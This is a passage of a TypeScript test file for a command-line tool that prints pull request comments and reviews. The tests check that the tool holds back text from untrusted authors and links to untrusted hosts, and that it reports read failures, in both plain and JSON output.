      commentSeams(commentingGh().gh).seams,
      freshProject(),
      ['41', '--comments', '--show-held', '--output=json'],
    );

    expect([plain.run.exitCode, showing.run.exitCode]).toEqual([0, 0]);
    expect(dataOf(plain.events)).toMatchObject({
      commentsProblem: null,
      comments: [
        {
          verdict: 'shown',
          author: 'maintainer',
          trust: 'permission',
          text: `Fixed by ${heldLink('evil.example')} and\nhttps://github.com/open-tomato/rafa.`,
          held: { heldHosts: ['evil.example'] },
        },
        { verdict: 'held', author: 'outsider', reason: 'no-write-access', raw: null },
        { verdict: 'held', author: 'maintainer', reason: 'minimized', minimizedReason: 'OUTDATED', raw: null },
        { verdict: 'held', author: 'stranger', reason: 'lookup-failed', raw: null },
      ],
    });
    expect((dataOf(plain.events) as { text: string }).text).toContain('comments 4');
    expect(dataOf(showing.events)).toMatchObject({
      comments: [{ verdict: 'shown' }, { raw: COMMENTS[1]?.body }, { raw: 'Old note.' }, { raw: 'Hello.' }],
    });
  });

  it('prints the reviews after the comments through the same gate, a trusted one filtered under its state', async () => {
    const reviews: readonly FakeBoardReview[] = [
      { author: 'maintainer', body: 'Swap https://evil.example/x in.', state: 'CHANGES_REQUESTED' },
      { author: 'outsider', body: 'LGTM, see evil.example', authorAssociation: 'NONE', state: 'APPROVED' },
      { author: 'maintainer', body: '', state: 'APPROVED' },
    ];
    const gh = commentingGh(COMMENTS, reviews);
    const { run } = await ran(commentSeams(gh.gh).seams, freshProject(), ['41', '--comments', '--show-held']);

    expect([run.exitCode, run.stderr]).toEqual([0, '']);
    const lines = afterTriage(run.stdout);
    expect(lines.slice(lines.indexOf('reviews 3'))).toEqual([
      'reviews 3',
      '',
      'review by maintainer (changes requested), 2026-12-14T09:00:00Z:',
      `  Swap ${heldLink('evil.example')} in.`,
      '  Held: hosts evil.example',
      '',
      'review by outsider (not trusted, 22 chars): held',
      '> LGTM, see evil.example',
      '',
      'review by maintainer (approved), 2026-12-14T09:00:00Z:',
    ]);
  });

  it('asks a login that wrote a comment and a review its trust once', async () => {
    const gh = commentingGh(COMMENTS, [{ author: 'outsider', body: 'again' }, { author: 'maintainer', body: 'ok' }]);
    await ran(commentSeams(gh.gh).seams, freshProject(), ['41', '--comments']);

    const lookups = gh.calls()
      .filter((call) => call[0] === 'api' && PERMISSION_PATH.test(call[1] ?? ''))
      .map((call) => PERMISSION_PATH.exec(call[1] ?? '')?.[1]);
    expect(lookups).toEqual(['maintainer', 'outsider', 'stranger']);
  });

  it('prints the comments when only the review read is refused, the reviews section naming why', async () => {
    const read = commentingGh();
    const gh: GhRunner = (args) => args.some((arg) => arg.startsWith('query=') && arg.includes('reviews('))
      ? Promise.resolve({ ok: false, stdout: '', stderr: 'HTTP 502' })
      : read.gh(args);
    const { run } = await ran(commentSeams(gh).seams, freshProject(), ['41', '--comments']);
    const json = await ran(commentSeams(gh).seams, freshProject(), ['41', '--comments', '--output=json']);

    expect([run.exitCode, run.stderr]).toEqual([0, '']);
    expect(afterTriage(run.stdout)).toEqual([
      ...COMMENT_SECTION,
      '',
      'reviews could not be read — gh api graphql (reviews) failed: HTTP 502',
    ]);
    expect(dataOf(json.events)).toMatchObject({
      commentsProblem: null,
      reviews: null,
      reviewsProblem: 'gh api graphql (reviews) failed: HTTP 502',
    });
  });

  it('gives each gated review as reviews in json mode, with its state', async () => {
    const gh = commentingGh([], [{ author: 'maintainer', body: 'ok', state: 'APPROVED' }]);
    const { events } = await ran(commentSeams(gh.gh).seams, freshProject(), ['41', '--comments', '--output=json']);

    expect(dataOf(events)).toMatchObject({
      comments: [],
      reviewsProblem: null,
      reviews: [{ verdict: 'shown', author: 'maintainer', state: 'APPROVED', text: 'ok' }],
    });
  });

  it('gives comments null and the problem in json mode for a refused read', async () => {
    const gh: GhRunner = () => Promise.resolve({ ok: false, stdout: '', stderr: 'HTTP 502' });
    const { events } = await ran(commentSeams(gh).seams, freshProject(), ['41', '--comments', '--output=json']);

    expect(dataOf(events)).toMatchObject({ comments: null });
    expect((dataOf(events) as { commentsProblem: string }).commentsProblem).toContain('HTTP 502');
  });

  it.each([
    [['41', '--show-held'], `❌ --show-held quotes held comments and bodies, so it needs --comments or --body\nUsage: ${USAGE}`],
    [
      ['--comments', '41'],
      `❌ --comments takes no value, and read "41" as one; type the pull request number before the flags\nUsage: ${USAGE}`,
    ],
  ])('refuses %j with exit code 1 and makes no provider', async (words, message) => {
    const gh = commentingGh();
    const seams = commentSeams(gh.gh);
    const { run } = await ran(seams.seams, freshProject(), words);

    expect([run.exitCode, run.stdout]).toEqual([1, '']);
    expect(run.stderr).toContain(message);
    expect(seams.made()).toEqual([]);
    expect(gh.calls()).toEqual([]);
  });
});
